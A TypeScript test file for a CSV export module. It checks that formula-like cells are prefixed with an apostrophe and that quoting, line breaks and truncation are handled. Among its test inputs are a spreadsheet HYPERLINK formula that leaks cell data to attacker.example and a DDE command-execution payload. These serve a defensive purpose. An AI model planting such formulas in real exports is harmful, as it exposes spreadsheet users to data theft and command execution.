import { describe, expect, test } from "bun:test";
import { CSV_BOM, MAX_CELL, csvCell, csvField, csvLine, csvNumber, csvText } from "../src/shared/csv";
import { parseCsv as parse } from "./export-fixture";

describe("a cell that a spreadsheet would take for a formula", () => {
  test.each([
    ["=1+1", "'=1+1"], ["+1", "'+1"], ["-1", "'-1"], ["@SUM(A1)", "'@SUM(A1)"],
    ['=HYPERLINK("http://attacker.example/?x="&A1,"click")', `'=HYPERLINK("http://attacker.example/?x="&A1,"click")`],
    ["=cmd|' /C calc'!A0", "'=cmd|' /C calc'!A0"],
  ])("%j is written as text, with an apostrophe in front", (value, written) => {
    expect(csvCell(value)).toBe(written);
  });

  test("so is one that begins with a tab, a carriage return or a line break, or has only spaces before its sign", () => {
    expect(csvCell("\t=1+1")).toBe("'\t=1+1");
    expect(csvCell("\r=1+1")).toBe("'\r=1+1");
    expect(csvCell("\n=1+1")).toBe("'\n=1+1");
    expect(csvCell("   =1+1")).toBe("'   =1+1");
    expect(csvCell(" \t @A1")).toBe("' \t @A1");
    expect(csvCell("\tplain")).toBe("'\tplain");
  });

  test("an ordinary text is left as it is, also when it has a sign inside", () => {
    for (const text of ["", "Missing ownership check", "a=b", "1+1", "name@example.com", "x - y", "GET /api/orders/1", "'=quoted already", "€5", "CWE-639"]) expect(csvCell(text)).toBe(text);
  });

  test("a text too long for a cell is cut and says so, and the cut one is checked for a formula as well", () => {
    const long = csvCell("a".repeat(MAX_CELL + 500));
    expect(long).toHaveLength(MAX_CELL + " [cut]".length);
    expect(long.endsWith(" [cut]")).toBe(true);
    expect(csvCell(`=${"a".repeat(MAX_CELL + 10)}`).startsWith("'=")).toBe(true);
    expect(csvCell("a".repeat(MAX_CELL))).toHaveLength(MAX_CELL);
  });

  test("a number is a number: a negative one is not made into text", () => {
    expect(csvNumber(-1)).toBe("-1");
    expect(csvNumber(42)).toBe("42");
    expect(csvNumber(Number.NaN)).toBe("");
    expect(csvNumber(Number.POSITIVE_INFINITY)).toBe("");
    expect(csvNumber(undefined)).toBe("");
  });
});

describe("the file", () => {
  test("holds the byte order mark, CRLF between records and one record for each row", () => {
    const text = csvText(["A", "B"], [["1", "2"], ["3", "4"]]);
    expect(text.startsWith(CSV_BOM)).toBe(true);
    expect(text).toBe(`${CSV_BOM}A,B\r\n1,2\r\n3,4\r\n`);
  });

  test("quotes a field that holds a comma, a quote or a line break, and doubles the quotes", () => {
    expect(csvField("plain")).toBe("plain");
    expect(csvField("a,b")).toBe('"a,b"');
    expect(csvField('say "hi"')).toBe('"say ""hi"""');
    expect(csvField("two\nlines")).toBe('"two\nlines"');
    expect(csvField("two\r\nlines")).toBe('"two\r\nlines"');
    expect(csvLine(["a", "b,c", 'd"e'])).toBe('a,"b,c","d""e"');
  });

  test("reads back as it was written, a formula and a line break inside a field included", () => {
    const rows = [["=SUM(A1:A9)", "Title, with a comma", 'He said "stop"', "line one\nline two", "é — ✓", ""], ["-1", "@home", "x", "y", "z", "w"]];
    const header = ["a", "b", "c", "d", "e", "f"];
    const text = csvText(header, rows.map(row => row.map(csvCell)));
    expect(parse(text)).toEqual([header, ["'=SUM(A1:A9)", "Title, with a comma", 'He said "stop"', "line one\nline two", "é — ✓", ""], ["'-1", "'@home", "x", "y", "z", "w"]]);
  });

  test("with no rows it is the header alone", () => {
    expect(csvText(["A"], [])).toBe(`${CSV_BOM}A\r\n`);
  });
});

describe("a cell that is not a text", () => {
  test("a missing value is an empty cell and a list is one line for each item", () => {
    expect(csvCell(undefined)).toBe("");
    expect(csvCell(null)).toBe("");
    expect(csvCell(["a,b", "c"])).toBe("a,b\nc");
    expect(csvCell(42)).toBe("42");
    expect(csvCell({ a: 1 })).toBe('{"a":1}');
  });

  test("a list is checked for a formula like any text", () => {
    expect(csvCell(["=1+1", "ok"])).toBe("'=1+1\nok");
  });
});
